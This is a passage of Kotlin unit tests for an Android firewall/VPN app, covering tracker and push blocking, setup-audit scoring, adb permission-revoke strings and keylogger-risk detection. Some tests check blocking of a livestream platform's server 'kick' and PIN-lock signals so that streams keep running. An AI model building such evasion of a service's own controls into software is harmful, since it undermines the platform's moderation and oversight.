            prefs = streamPrefs,
            net = wifiFgNet.copy(foregroundPackage = "sg.bigo.live"),
            endpoints = emptyList(),
            dnsBlocklist = emptyList()
        )
        assertEquals(PacketDecision.ALLOWED, streamMediaEval.decision)

        val streamTelemetryEval = evaluator.evaluatePacket(
            uid = 10302,
            rule = bigoRule,
            packet = tcpPacket("statscollector.sd-rtn.com", 443),
            prefs = streamPrefs,
            net = wifiFgNet.copy(foregroundPackage = "sg.bigo.live"),
            endpoints = emptyList(),
            dnsBlocklist = emptyList()
        )
        assertEquals(PacketDecision.BG_TRACKER_BLOCKED, streamTelemetryEval.decision)

        val bigoLogEval = evaluator.evaluatePacket(
            uid = 10302,
            rule = bigoRule,
            packet = tcpPacket("log.bigo.tv", 443),
            prefs = streamPrefs,
            net = wifiFgNet.copy(foregroundPackage = "sg.bigo.live"),
            endpoints = emptyList(),
            dnsBlocklist = emptyList()
        )
        assertEquals(PacketDecision.BG_TRACKER_BLOCKED, bigoLogEval.decision)

        // 3. Isolation Box enforces strip ads/trackers and IP/Location blocking
        val isoRule = AppRuleEntity(
            packageName = "com.untrusted.iso",
            uid = 10303,
            appName = "Untrusted App",
            isSystemApp = false
        )
        val isoPrefs = FirewallPreferences(
            isolatedPackages = setOf("com.untrusted.iso"),
            isolationSessionActive = true,
            isolationStripAdsTrackers = true,
            isolationBlockIpAndLocation = true,
            isolationBlockCleartextQuicStun = true,
            adBlockerGlobalEnabled = false,
            blockIpSharingGlobal = false,
            blockLocationEndpointsGlobal = false
        )
        val isoNet = wifiFgNet.copy(foregroundPackage = "com.untrusted.iso")
        val isoAdEval = evaluator.evaluatePacket(
            uid = 10303,
            rule = isoRule,
            packet = tcpPacket("pagead2.googlesyndication.com", 443),
            prefs = isoPrefs,
            net = isoNet,
            endpoints = emptyList(),
            dnsBlocklist = listOf(DnsBlocklistEntity("googlesyndication.com", BlocklistCategory.ADS.name))
        )
        assertEquals(PacketDecision.ISOLATION_BLOCKED, isoAdEval.decision)

        val isoStunEval = evaluator.evaluatePacket(
            uid = 10303,
            rule = isoRule,
            packet = tcpPacket("", 3478, proto = 17, destIp = "198.51.100.5"),
            prefs = isoPrefs,
            net = isoNet,
            endpoints = emptyList(),
            dnsBlocklist = emptyList()
        )
        assertEquals(PacketDecision.ISOLATION_BLOCKED, isoStunEval.decision)

        val isoIpEval = evaluator.evaluatePacket(
            uid = 10303,
            rule = isoRule,
            packet = tcpPacket("api.ipify.org", 443),
            prefs = isoPrefs,
            net = isoNet,
            endpoints = emptyList(),
            dnsBlocklist = emptyList()
        )
        assertEquals(PacketDecision.IP_SHARING_BLOCKED, isoIpEval.decision)

        val isoLocEval = evaluator.evaluatePacket(
            uid = 10303,
            rule = isoRule,
            packet = tcpPacket("ipapi.co", 443),
            prefs = isoPrefs,
            net = isoNet,
            endpoints = emptyList(),
            dnsBlocklist = emptyList()
        )
        assertEquals(PacketDecision.LOCATION_BLOCKED, isoLocEval.decision)

        // 4. DiscoveryScannerEngine classification + modification drift scan
        val hitStream = com.example.vpn.DiscoveryScannerEngine.classifyObservation(
            packageName = "sg.bigo.live",
            appName = "Bigo Live",
            domain = "statscollector.sd-rtn.com",
            destIp = "1.2.3.4",
            protocolNumber = 6,
            destPort = 443,
            decision = PacketDecision.ALLOWED,
            modeSeen = "OPEN"
        )
        assertEquals(com.example.data.model.DiscoveryCategory.LIVESTREAM_TELEMETRY, hitStream?.category)

        val hitPush = com.example.vpn.DiscoveryScannerEngine.classifyObservation(
            packageName = "sg.bigo.live",
            appName = "Bigo Live",
            domain = "fcm.googleapis.com",
            destIp = "1.2.3.5",
            protocolNumber = 6,
            destPort = 443,
            decision = PacketDecision.ALLOWED,
            modeSeen = "SECURE"
        )
        assertEquals(com.example.data.model.DiscoveryCategory.PUSH_CONTROL, hitPush?.category)

        val hitIp = com.example.vpn.DiscoveryScannerEngine.classifyObservation(
            packageName = "com.chat.app",
            appName = "Chat App",
            domain = "api.ipify.org",
            destIp = "1.2.3.6",
            protocolNumber = 6,
            destPort = 443,
            decision = PacketDecision.ALLOWED,
            modeSeen = "OPEN"
        )
        assertEquals(com.example.data.model.DiscoveryCategory.IP_SHARING, hitIp?.category)

        val hitLoc = com.example.vpn.DiscoveryScannerEngine.classifyObservation(
            packageName = "com.chat.app",
            appName = "Chat App",
            domain = "ipapi.co",
            destIp = "1.2.3.7",
            protocolNumber = 6,
            destPort = 443,
            decision = PacketDecision.ALLOWED,
            modeSeen = "OPEN"
        )
        assertEquals(com.example.data.model.DiscoveryCategory.LOCATION, hitLoc?.category)

        val hitAd = com.example.vpn.DiscoveryScannerEngine.classifyObservation(
            packageName = "com.chat.app",
            appName = "Chat App",
            domain = "ads.doubleclick.net",
            destIp = "1.2.3.8",
            protocolNumber = 6,
            destPort = 443,
            decision = PacketDecision.ALLOWED,
            modeSeen = "OPEN"
        )
        assertEquals(com.example.data.model.DiscoveryCategory.AD, hitAd?.category)

        val hitTracker = com.example.vpn.DiscoveryScannerEngine.classifyObservation(
            packageName = "com.chat.app",
            appName = "Chat App",
            domain = "events.appsflyer.com",
            destIp = "1.2.3.9",
            protocolNumber = 6,
            destPort = 443,
            decision = PacketDecision.ALLOWED,
            modeSeen = "OPEN"
        )
        assertEquals(com.example.data.model.DiscoveryCategory.TRACKER, hitTracker?.category)

        val driftedPerm = com.example.data.model.AppPermissionEntry(
            permissionName = android.Manifest.permission.ACCESS_FINE_LOCATION,
            shortLabel = "Precise Location",
            description = "GPS",
            domain = com.example.data.model.PermissionDomain.LOCATION,
            isOsGranted = true,
            userAllowed = false,
            isDangerousOrSpecial = true,
            isSpecialAppOp = false
        )
        val driftedProfile = com.example.data.model.AppPermissionProfile(
            packageName = "com.chat.app",
            appName = "Chat App",
            isSystemApp = false,
            isCriticalCoreOs = false,
            installerLabel = "Store",
            isSideloaded = false,
            isNetworkBlocked = false,
            isAppLocked = false,
            privacyRiskScore = 60,
            entries = listOf(driftedPerm)
        )
        val modFindings = com.example.vpn.DiscoveryScannerEngine.scanForModifications(
            rules = listOf(isoRule.copy(applyRules = false)),
            permissionProfiles = listOf(driftedProfile),
            modeSeen = "OPEN"
        )
        assertTrue(modFindings.any { it.packageName == "com.untrusted.iso" && it.hostOrIp == "rule:apply_rules_off" })
        assertTrue(modFindings.any { it.packageName == "com.chat.app" && it.hostOrIp.startsWith("perm:os_drift_") })

        // 5. Strict Zero-Log DoH flags + SetupAuditEngine flaws
        assertTrue(DohProvider.MULLVAD_ADBLOCK.isStrictZeroLog)
        assertTrue(DohProvider.MULLVAD.isStrictZeroLog)
        assertTrue(DohProvider.DNS0_ZERO.isStrictZeroLog)
        assertTrue(DohProvider.QUAD9.isStrictZeroLog)
        assertFalse(DohProvider.CLOUDFLARE.isStrictZeroLog)

        val flawedPrefs = FirewallPreferences(
            isLockdownMode = true,
            streamHoldPreserveMediaOnKillSwitch = false,
            vpnStrictZeroLogMode = false,
            dohEnabled = true,
            dohProvider = DohProvider.CLOUDFLARE,
            allowPlaintextDnsFallback = true,
            disableSystemPtrLookups = false,
            blockIpSharingGlobal = false,
            blockLocationEndpointsGlobal = false
        )
        val flaws = com.example.vpn.SetupAuditEngine.analyze(
            isVpnRunning = false,
            prefs = flawedPrefs,
            net = wifiFgNet,
            audit = com.example.data.model.DeviceSecurityAuditReport(),
            readiness = com.example.ui.PermissionReadinessState(
                hasPhoneState = true,
                hasNotifications = true,
                hasUsageAccess = false,
                isBatteryUnrestricted = false
            ),
            appRules = listOf(
                bigoRule.copy(streamHoldEnabled = false),
                isoRule.copy(applyRules = false)
            ),
            permissionProfiles = listOf(driftedProfile),
            antiDisconnectKillers = emptyList()
        )
        val flawIds = flaws.map { it.id }.toSet()
        assertTrue(flawIds.contains("vpn_not_running"))
        assertTrue(flawIds.contains("vpn_logging_enabled"))
        assertTrue(flawIds.contains("non_zero_log_doh"))
        assertTrue(flawIds.contains("plaintext_dns_fallback"))
        assertTrue(flawIds.contains("system_ptr_lookup_leak"))
        assertTrue(flawIds.contains("ip_sharing_open"))
        assertTrue(flawIds.contains("location_endpoints_open"))
        assertTrue(flawIds.contains("lockdown_cuts_streams"))
        assertTrue(flawIds.contains("bypassed_app_rules"))
        assertTrue(flawIds.contains("permission_drift"))
        assertEquals(DohProvider.MULLVAD_ADBLOCK, com.example.vpn.SetupAuditEngine.recommendedZeroLogDoh())
    }

    @Test
    fun v7_pushBlocker_streamMediaOnly_permAll_and_securityScore() {
        val evaluator = RuleEvaluator()
        val wifiFgNet = ActiveNetworkState(
            transport = ActiveTransport.WIFI,
            foregroundPackage = "com.test.pushapp"
        )
        val wifiBgNet = ActiveNetworkState(
            transport = ActiveTransport.WIFI,
            foregroundPackage = "com.android.launcher"
        )
        fun tcpPacket(domain: String, destPort: Int, proto: Int = 6, destIp: String = "93.184.216.34") = ParsedPacket(
            ipVersion = 4,
            protocolNumber = proto,
            protocolName = if (proto == 17) "UDP" else "TCP",
            sourceIp = "10.215.173.1",
            destIp = destIp,
            sourcePort = 52001,
            destPort = destPort,
            headerLength = 20,
            payloadOffset = 40,
            payloadLength = 32,
            totalLength = 72,
            dnsQueryDomain = domain
        )

        // 1. Per-app FG push blocker blocks FCM & port 5228 in FG, allows in BG when BG push toggle is OFF
        val fgPushRule = AppRuleEntity(
            packageName = "com.test.pushapp",
            uid = 10401,
            appName = "Push Test",
            isSystemApp = false,
            blockPushForeground = true,
            blockPushBackground = false,
            blockPushInApp = false,
            blockOverlayTriggers = false
        )
        val basePrefs = FirewallPreferences(
            adBlockerGlobalEnabled = false,
            blockPushGlobal = false,
            blockPushMqttPorts = true,
            blockOverlaySignalingGlobal = false
        )
        val fgFcmEval = evaluator.evaluatePacket(
            uid = 10401,
            rule = fgPushRule,
            packet = tcpPacket("fcm.googleapis.com", 443),
            prefs = basePrefs,
            net = wifiFgNet,
            endpoints = emptyList(),
            dnsBlocklist = emptyList()
        )
        assertEquals(PacketDecision.PUSH_BLOCKED, fgFcmEval.decision)

        val fgPort5228Eval = evaluator.evaluatePacket(
            uid = 10401,
            rule = fgPushRule,
            packet = tcpPacket("", 5228),
            prefs = basePrefs,
            net = wifiFgNet,
            endpoints = emptyList(),
            dnsBlocklist = emptyList()
        )
        assertEquals(PacketDecision.PUSH_BLOCKED, fgPort5228Eval.decision)

        val bgFcmAllowed = evaluator.evaluatePacket(
            uid = 10401,
            rule = fgPushRule,
            packet = tcpPacket("fcm.googleapis.com", 443),
            prefs = basePrefs,
            net = wifiBgNet,
            endpoints = emptyList(),
            dnsBlocklist = emptyList()
        )
        assertEquals(PacketDecision.ALLOWED, bgFcmAllowed.decision)

        // 2. Per-app BG push blocker blocks OneSignal & MQTT port 1883 in BG
        val bgPushRule = fgPushRule.copy(blockPushForeground = false, blockPushBackground = true)
        val bgOneSignalEval = evaluator.evaluatePacket(
            uid = 10401,
            rule = bgPushRule,
            packet = tcpPacket("api.onesignal.com", 443),
            prefs = basePrefs,
            net = wifiBgNet,
            endpoints = emptyList(),
            dnsBlocklist = emptyList()
        )
        assertEquals(PacketDecision.PUSH_BLOCKED, bgOneSignalEval.decision)

        val bgMqttEval = evaluator.evaluatePacket(
            uid = 10401,
            rule = bgPushRule,
            packet = tcpPacket("", 1883),
            prefs = basePrefs,
            net = wifiBgNet,
            endpoints = emptyList(),
            dnsBlocklist = emptyList()
        )
        assertEquals(PacketDecision.PUSH_BLOCKED, bgMqttEval.decision)

        // 3. Per-app In-App prompt & overlay trigger blockers
        val inAppRule = fgPushRule.copy(blockPushForeground = false, blockPushInApp = true, blockOverlayTriggers = true)
        val fiamEval = evaluator.evaluatePacket(
            uid = 10401,
            rule = inAppRule,
            packet = tcpPacket("firebaseinappmessaging.googleapis.com", 443),
            prefs = basePrefs,
            net = wifiFgNet,
            endpoints = emptyList(),
            dnsBlocklist = emptyList()
        )
        assertEquals(PacketDecision.PUSH_BLOCKED, fiamEval.decision)

        val popupOverlayEval = evaluator.evaluatePacket(
            uid = 10401,
            rule = inAppRule,
            packet = tcpPacket("popup.bigo.tv", 443),
            prefs = basePrefs,
            net = wifiFgNet,
            endpoints = emptyList(),
            dnsBlocklist = emptyList()
        )
        assertEquals(PacketDecision.PUSH_BLOCKED, popupOverlayEval.decision)

        // 4. streamMediaOnlyMode pins media socket across Lockdown while blocking push, overlay, and telemetry
        val mediaOnlyRule = AppRuleEntity(
            packageName = "sg.bigo.live",
            uid = 10402,
            appName = "Bigo Live",
            isSystemApp = false,
            isLivestreamSafe = true,
            streamMediaOnlyMode = true
        )
        val lockdownStreamPrefs = basePrefs.copy(
            isLockdownMode = true,
            streamHoldPreserveMediaOnKillSwitch = true,
            streamBlockPushAndTelemetry = true
        )
        val bigoNet = wifiFgNet.copy(foregroundPackage = "sg.bigo.live")
        assertEquals(
            PacketDecision.ALLOWED,
            evaluator.evaluatePacket(10402, mediaOnlyRule, tcpPacket("live-media.bigo.tv", 443), lockdownStreamPrefs, bigoNet, emptyList(), emptyList()).decision
        )
        assertEquals(
            PacketDecision.PUSH_BLOCKED,
            evaluator.evaluatePacket(10402, mediaOnlyRule, tcpPacket("push.bigo.tv", 443), lockdownStreamPrefs, bigoNet, emptyList(), emptyList()).decision
        )
        assertEquals(
            PacketDecision.PUSH_BLOCKED,
            evaluator.evaluatePacket(10402, mediaOnlyRule, tcpPacket("popup.bigo.tv", 443), lockdownStreamPrefs, bigoNet, emptyList(), emptyList()).decision
        )
        assertEquals(
            PacketDecision.BG_TRACKER_BLOCKED,
            evaluator.evaluatePacket(10402, mediaOnlyRule, tcpPacket("log.bigo.tv", 443), lockdownStreamPrefs, bigoNet, emptyList(), emptyList()).decision
        )

        // 5. DiscoveryScannerEngine tags popup.bigo.tv and ports 5228/1883 as PUSH_CONTROL
        assertEquals(
            com.example.data.model.DiscoveryCategory.PUSH_CONTROL,
            com.example.vpn.DiscoveryScannerEngine.classifyObservation("sg.bigo.live", "Bigo Live", "popup.bigo.tv", "1.2.3.4", 6, 443, PacketDecision.ALLOWED, "OPEN")?.category
        )
        assertEquals(
            com.example.data.model.DiscoveryCategory.PUSH_CONTROL,
            com.example.vpn.DiscoveryScannerEngine.classifyObservation("com.chat.app", "Chat", "", "1.2.3.5", 6, 5228, PacketDecision.ALLOWED, "OPEN")?.category
        )
        assertEquals(
            com.example.data.model.DiscoveryCategory.PUSH_CONTROL,
            com.example.vpn.DiscoveryScannerEngine.classifyObservation("com.chat.app", "Chat", "", "1.2.3.6", 6, 1883, PacketDecision.ALLOWED, "OPEN")?.category
        )

        // 6. AppPermissionsEngine.buildAdbRevokeScript emits pm revoke + appops POST_NOTIFICATION and skips Core OS
        val notifEntry = com.example.data.model.AppPermissionEntry(
            permissionName = "android.permission.POST_NOTIFICATIONS",
            shortLabel = "Post Notifications",
            description = "Alerts",
            domain = com.example.data.model.PermissionDomain.SPECIAL_ELEVATED,
            isOsGranted = true,
            userAllowed = false,
            isDangerousOrSpecial = true,
            isSpecialAppOp = false
        )
        val userNotifProfile = com.example.data.model.AppPermissionProfile(
            packageName = "com.example.noisy",
            appName = "Noisy App",
            isSystemApp = false,
            isCriticalCoreOs = false,
            installerLabel = "Store",
            isSideloaded = false,
            isNetworkBlocked = false,
            isAppLocked = false,
            privacyRiskScore = 20,
            entries = listOf(notifEntry)
        )
        val coreOsProfile = userNotifProfile.copy(
            packageName = "com.android.systemui",
            appName = "System UI",
            isSystemApp = true,
            isCriticalCoreOs = true
        )
        val adbScript = com.example.tools.AppPermissionsEngine.buildAdbRevokeScript(listOf(userNotifProfile, coreOsProfile))
        assertTrue(adbScript.contains("adb shell pm revoke com.example.noisy android.permission.POST_NOTIFICATIONS"))
        assertTrue(adbScript.contains("adb shell appops set com.example.noisy POST_NOTIFICATION ignore"))
        assertFalse(adbScript.any { it.contains("com.android.systemui") })

        // 7. SetupAuditEngine emits push_messaging_open & livestream_overlay_active and scores accurately
        val overlayProfile = com.example.data.model.AppPermissionProfile(
            packageName = "sg.bigo.live",
            appName = "Bigo Live",
            isSystemApp = false,
            isCriticalCoreOs = false,
            installerLabel = "Store",
            isSideloaded = false,
            isNetworkBlocked = false,
            isAppLocked = false,
            privacyRiskScore = 40,
            entries = listOf(
                com.example.data.model.AppPermissionEntry(
                    permissionName = android.Manifest.permission.SYSTEM_ALERT_WINDOW,
                    shortLabel = "Draw Over Apps",
                    description = "Overlay",
                    domain = com.example.data.model.PermissionDomain.SPECIAL_ELEVATED,
                    isOsGranted = true,
                    userAllowed = true,
                    isDangerousOrSpecial = true,
                    isSpecialAppOp = true
                )
            )
        )
        val flaws = com.example.vpn.SetupAuditEngine.analyze(
            isVpnRunning = true,
            prefs = basePrefs.copy(
                vpnStrictZeroLogMode = true,
                dohEnabled = true,
                dohProvider = DohProvider.MULLVAD_ADBLOCK,
                allowPlaintextDnsFallback = false,
                disableSystemPtrLookups = true,
                blockIpSharingGlobal = true,
                blockLocationEndpointsGlobal = true,
                ipv6LeakProtection = true,
                blockQuicUdp443 = true,
                blockStunWebRtcLeaks = true,
                backgroundDiscoveryScanEnabled = true,
                preventAutoDisconnect = true,
                autoReconnectOnRevoke = true,
                pinVaultEnabled = true,
                pinHash = "sha256_configured_hash",
                blockLogSharingGlobal = true,
                autoIntelligentMode = com.example.data.model.AutoIntelligentMode.AUTO_ADAPT
            ),
            net = wifiFgNet,
            audit = com.example.data.model.DeviceSecurityAuditReport(),
            readiness = com.example.ui.PermissionReadinessState(
                hasPhoneState = true,
                hasNotifications = true,
                hasUsageAccess = true,
                isBatteryUnrestricted = true
            ),
            appRules = listOf(mediaOnlyRule),
            permissionProfiles = listOf(overlayProfile),
            antiDisconnectKillers = emptyList()
        )
        val ids = flaws.map { it.id }.toSet()
        assertTrue(ids.contains("push_messaging_open"))
        assertTrue(ids.contains("livestream_overlay_active"))

        val score = com.example.vpn.SetupAuditEngine.computeSecurityScore(flaws)
        val expectedPenalty = score.criticalCount * 12 + score.warningCount * 5 + score.tipCount * 2
        assertEquals((100 - expectedPenalty).coerceIn(0, 100), score.score)
        assertEquals(1, score.warningCount)
        assertEquals(1, score.tipCount)
        assertEquals(0, score.criticalCount)
        assertEquals(93, score.score)
        assertEquals("A", score.gradeLabel)
    }

    @Test
    fun v8_perAppAudit_directionBlock_noLog_logShare_streamControls_sinkholeSeal_and_autoMode() {
        val evaluator = RuleEvaluator()
        val wifiFgNet = ActiveNetworkState(
            transport = ActiveTransport.WIFI,
            foregroundPackage = "sg.bigo.live"
        )
        fun tcpPacket(domain: String, destPort: Int = 443, proto: Int = 6, destIp: String = "93.184.216.34") = ParsedPacket(
            ipVersion = 4,
            protocolNumber = proto,
            protocolName = if (proto == 17) "UDP" else "TCP",
            sourceIp = "10.215.173.1",
            destIp = destIp,
            sourcePort = 52123,
            destPort = destPort,
            headerLength = 20,
            payloadOffset = 40,
            payloadLength = 32,
            totalLength = 72,
            dnsQueryDomain = domain
        )

        // 1. Incoming / Outgoing data share blocking
        val dirRule = AppRuleEntity(
            packageName = "com.dir.test",
            uid = 10501,
            appName = "Dir Test",
            isSystemApp = false,
            blockOutgoingData = true,
            blockIncomingData = false
        )
        val openPrefs = FirewallPreferences(adBlockerGlobalEnabled = false)
        assertEquals(
            PacketDecision.DIRECTION_BLOCKED,
            evaluator.evaluatePacket(
                uid = 10501, rule = dirRule, packet = tcpPacket("api.dir.test"),
                prefs = openPrefs, net = wifiFgNet.copy(foregroundPackage = "com.dir.test"),
                endpoints = emptyList(), dnsBlocklist = emptyList(), isInbound = false
            ).decision
        )
        assertEquals(
            PacketDecision.ALLOWED,
            evaluator.evaluatePacket(
                uid = 10501, rule = dirRule, packet = tcpPacket("api.dir.test"),
                prefs = openPrefs, net = wifiFgNet.copy(foregroundPackage = "com.dir.test"),
                endpoints = emptyList(), dnsBlocklist = emptyList(), isInbound = true
            ).decision
        )
        val inBlockRule = dirRule.copy(blockOutgoingData = false, blockIncomingData = true)
        assertEquals(
            PacketDecision.DIRECTION_BLOCKED,
            evaluator.evaluatePacket(
                uid = 10501, rule = inBlockRule, packet = tcpPacket("api.dir.test"),
                prefs = openPrefs, net = wifiFgNet.copy(foregroundPackage = "com.dir.test"),
                endpoints = emptyList(), dnsBlocklist = emptyList(), isInbound = true
            ).decision
        )

        // 2. Per-app & Global Log/Crash sharing blocking
        val logShareRule = AppRuleEntity(
            packageName = "com.log.test",
            uid = 10502,
            appName = "Log Test",
            isSystemApp = false,
            blockLogSharing = true
        )
        assertEquals(
            PacketDecision.LOG_SHARE_BLOCKED,
            evaluator.evaluatePacket(
                uid = 10502, rule = logShareRule, packet = tcpPacket("ingest.sentry.io"),
                prefs = openPrefs, net = wifiFgNet.copy(foregroundPackage = "com.log.test"),
                endpoints = emptyList(), dnsBlocklist = emptyList()
            ).decision
        )
        val globalLogPrefs = openPrefs.copy(blockLogSharingGlobal = true)
        assertEquals(
            PacketDecision.LOG_SHARE_BLOCKED,
            evaluator.evaluatePacket(
                uid = 10502, rule = logShareRule.copy(blockLogSharing = false),
                packet = tcpPacket("crashlyticsreports-pa.googleapis.com"),
                prefs = globalLogPrefs, net = wifiFgNet.copy(foregroundPackage = "com.log.test"),
                endpoints = emptyList(), dnsBlocklist = emptyList()
            ).decision
        )

        // 3. Livestream PIN-lock trigger & server-cut signal blocking while live media stays ALLOWED
        val streamRule = AppRuleEntity(
            packageName = "sg.bigo.live",
            uid = 10503,
            appName = "Bigo Live",
            isSystemApp = false,
            isLivestreamSafe = true,
            streamHoldEnabled = true,
            streamDisablePinLockTrigger = true,
            streamBlockServerCutSignals = true,
            streamBlockOverlayEnabled = true
        )
        val streamPrefs = openPrefs.copy(
            isLockdownMode = true,
            livestreamAntiCutEnabled = true,
            streamHoldPreserveMediaOnKillSwitch = true
        )
        assertEquals(
            PacketDecision.STREAM_CUT_BLOCKED,
            evaluator.evaluatePacket(
                uid = 10503, rule = streamRule, packet = tcpPacket("pinlock.bigo.tv"),
                prefs = streamPrefs, net = wifiFgNet, endpoints = emptyList(), dnsBlocklist = emptyList()
            ).decision
        )
        assertEquals(
            PacketDecision.STREAM_CUT_BLOCKED,
            evaluator.evaluatePacket(
                uid = 10503, rule = streamRule, packet = tcpPacket("kick.bigo.tv"),
                prefs = streamPrefs, net = wifiFgNet, endpoints = emptyList(), dnsBlocklist = emptyList()
            ).decision
        )
        assertEquals(
            PacketDecision.ALLOWED,
            evaluator.evaluatePacket(
                uid = 10503, rule = streamRule, packet = tcpPacket("live-media.bigo.tv"),
                prefs = streamPrefs, net = wifiFgNet, endpoints = emptyList(), dnsBlocklist = emptyList()
            ).decision
        )

        // 4. DiscoveryScannerEngine classifies PIN-lock/cut hosts & log-sharing hosts for sinkhole seal
        assertEquals(
            com.example.data.model.DiscoveryCategory.PUSH_CONTROL,
            com.example.vpn.DiscoveryScannerEngine.classifyObservation(
                "sg.bigo.live", "Bigo Live", "pinlock.bigo.tv", "1.2.3.4", 6, 443, PacketDecision.ALLOWED, "OPEN"
            )?.category
        )
        assertEquals(
            com.example.data.model.DiscoveryCategory.TRACKER,
            com.example.vpn.DiscoveryScannerEngine.classifyObservation(
                "com.log.test", "Log Test", "ingest.sentry.io", "1.2.3.5", 6, 443, PacketDecision.ALLOWED, "OPEN"
            )?.category
        )

        // 5. AppAuditAndSecurityEngine.buildPerAppAudit counts online/offline logs, sharing tags & suggestions
        val sampleLogs = listOf(
            com.example.data.local.ConnectionLogEntity(
                timestampMs = 1L,
                uid = 10503,
                packageName = "sg.bigo.live",
                appName = "Bigo Live",
                transportLabel = "Wi-Fi",
                protocol = "TCP",
                sourceIp = "10.215.173.1",
                destIp = "1.1.1.1",
                destPort = 443,
                resolvedDomain = "ingest.sentry.io",
                decision = PacketDecision.ALLOWED.name,
                bytesUp = 512L,
                isOnlineState = true
            ),
            com.example.data.local.ConnectionLogEntity(
                timestampMs = 2L,
                uid = 10503,
                packageName = "sg.bigo.live",
                appName = "Bigo Live",
                transportLabel = "No Active Link",
                protocol = "TCP",
                sourceIp = "10.215.173.1",
                destIp = "1.1.1.2",
                destPort = 443,
                resolvedDomain = "api.ipify.org",
                decision = PacketDecision.ALLOWED.name,
                bytesUp = 256L,
                isOnlineState = false
            )
        )
        val report = com.example.vpn.AppAuditAndSecurityEngine.buildPerAppAudit(
            rule = AppRuleEntity(
                packageName = "sg.bigo.live", uid = 10503, appName = "Bigo Live",
                isSystemApp = false, isLivestreamSafe = true
            ),
            logs = sampleLogs,
            permProfile = null,
            endpoints = emptyList(),
            prefs = openPrefs
        )
        assertEquals(1, report.onlineLogsCount)
        assertEquals(1, report.offlineLogsCount)
        assertTrue(report.sharingTags.any { it.contains("Crash") || it.contains("Log") })
        assertTrue(report.sharingTags.any { it.contains("IP") || it.contains("STUN") })
        assertTrue(report.suggestions.isNotEmpty())

        // 6. AutoIntelligentMode presets configure security posture as expected
        val privPreset = com.example.vpn.AppAuditAndSecurityEngine.applyIntelligentModePreset(
            openPrefs, com.example.data.model.AutoIntelligentMode.PRIVACY_STRICT
        )
        assertTrue(privPreset.vpnStrictZeroLogMode)
        assertTrue(privPreset.blockLogSharingGlobal)
        assertTrue(privPreset.blockIpSharingGlobal)
        assertTrue(privPreset.antiKeyloggerEnabled)

        val livePreset = com.example.vpn.AppAuditAndSecurityEngine.applyIntelligentModePreset(
            openPrefs, com.example.data.model.AutoIntelligentMode.LIVESTREAM_FORTRESS
        )
        assertTrue(livePreset.livestreamAntiCutEnabled)
        assertTrue(livePreset.streamHoldPreserveMediaOnKillSwitch)
        assertTrue(livePreset.streamBlockPushAndTelemetry)

        val payPreset = com.example.vpn.AppAuditAndSecurityEngine.applyIntelligentModePreset(
            openPrefs, com.example.data.model.AutoIntelligentMode.BANKING_SHIELD
        )
        assertTrue(payPreset.paymentShieldMode)
        assertTrue(payPreset.antiTapjackingEnabled)
        assertTrue(payPreset.blockPlaintextHttp)

        val ztPreset = com.example.vpn.AppAuditAndSecurityEngine.applyIntelligentModePreset(
            openPrefs, com.example.data.model.AutoIntelligentMode.ZERO_TRUST_MAX
        )
        assertTrue(ztPreset.isLockdownMode)
        assertTrue(ztPreset.sinkholeAutoSealEnabled)
        assertTrue(ztPreset.noLogGlobalPolicy)

        // 7. SetupAuditEngine mode-aware v9 findings
        val v9Flaws = com.example.vpn.SetupAuditEngine.analyze(
            isVpnRunning = true,
            prefs = openPrefs.copy(
                blockLogSharingGlobal = false,
                ddosProtectionEnabled = false,
                antiTapjackingEnabled = false,
                antiKeyloggerEnabled = false,
                autoIntelligentMode = com.example.data.model.AutoIntelligentMode.MANUAL
            ),
            net = wifiFgNet,
            audit = com.example.data.model.DeviceSecurityAuditReport(),
            readiness = com.example.ui.PermissionReadinessState(
                hasPhoneState = true, hasNotifications = true, hasUsageAccess = true, isBatteryUnrestricted = true
            ),
            appRules = emptyList(),
            permissionProfiles = emptyList(),
            antiDisconnectKillers = emptyList(),
            pendingSinkholeCount = 4,
            keyloggerRisks = listOf(
                com.example.data.model.KeyloggerRiskApp(
                    packageName = "com.bad.ime",
                    appName = "Bad Keyboard",
                    isSystemApp = false,
                    reason = "3rd-party keyboard with INTERNET",
                    severity = com.example.data.model.ThreatSeverity.HIGH,
                    isCustomIme = true
                )
            )
        )
        val v9Ids = v9Flaws.map { it.id }.toSet()
        assertTrue(v9Ids.contains("unsealed_sinkhole_items"))
        assertTrue(v9Ids.contains("log_sharing_open"))
        assertTrue(v9Ids.contains("anti_ddos_off"))
        assertTrue(v9Ids.contains("anti_tapjack_off"))
        assertTrue(v9Ids.contains("anti_keylogger_off"))
        assertTrue(v9Ids.contains("auto_mode_manual"))

        val keylogOnFlaws = com.example.vpn.SetupAuditEngine.analyze(
            isVpnRunning = true,
            prefs = openPrefs.copy(antiKeyloggerEnabled = true),
            net = wifiFgNet,
            audit = com.example.data.model.DeviceSecurityAuditReport(),
            readiness = com.example.ui.PermissionReadinessState(
                hasPhoneState = true, hasNotifications = true, hasUsageAccess = true, isBatteryUnrestricted = true
            ),
            appRules = emptyList(),
            permissionProfiles = emptyList(),
            antiDisconnectKillers = emptyList(),
            keyloggerRisks = listOf(
                com.example.data.model.KeyloggerRiskApp(
                    packageName = "com.bad.ime",
                    appName = "Bad Keyboard",
                    isSystemApp = false,
                    reason = "3rd-party keyboard with INTERNET",
                    severity = com.example.data.model.ThreatSeverity.HIGH,
                    isCustomIme = true
                )
            )
        )
        assertTrue(keylogOnFlaws.any { it.id == "keylogger_risk_detected" })
    }

    @Test
    fun v10_extendedPerAppControls_playServices_otherVpn_blur_rawIp_shortConn_and_adsTwoWay() {
        val evaluator = RuleEvaluator()
        val selfPkg = "com.aistudio.netfvpsuper.xkwmvr"
        val targetPkg = "com.example.targetapp"
        val baseRule = AppRuleEntity(
            packageName = targetPkg,
            uid = 10991,
            appName = "Target App",
            isSystemApp = false,
            allowWifi = true,
            allowForeground = true,
            allowBackground = true
        )
        val selfRule = baseRule.copy(packageName = selfPkg, uid = 10999, appName = "Net FVP Super")
        val openPrefs = FirewallPreferences(
            adBlockerGlobalEnabled = false,
            blockPlaintextHttp = false,
            blockQuicUdp443 = false,
            blockOtherVpnsGlobal = false
        )
        val wifiFgNet = ActiveNetworkState(
            transport = ActiveTransport.WIFI,
            isScreenOn = true,
            foregroundPackage = targetPkg
        )

        // 1. Other VPN access blocker (per-app + global) & strict self-protection
        val wgPacket = ParsedPacket(
            ipVersion = 4, protocolNumber = 17, protocolName = "UDP",
            sourceIp = "10.215.173.1", destIp = "185.65.134.1",
            sourcePort = 54000, destPort = 51820,
            headerLength = 20, payloadOffset = 28, payloadLength = 148, totalLength = 176
        )
        assertTrue(RuleEvaluator.isOtherVpnEndpoint("wg.nordvpn.com", 443))
        assertTrue(RuleEvaluator.isOtherVpnEndpoint("", 1194))
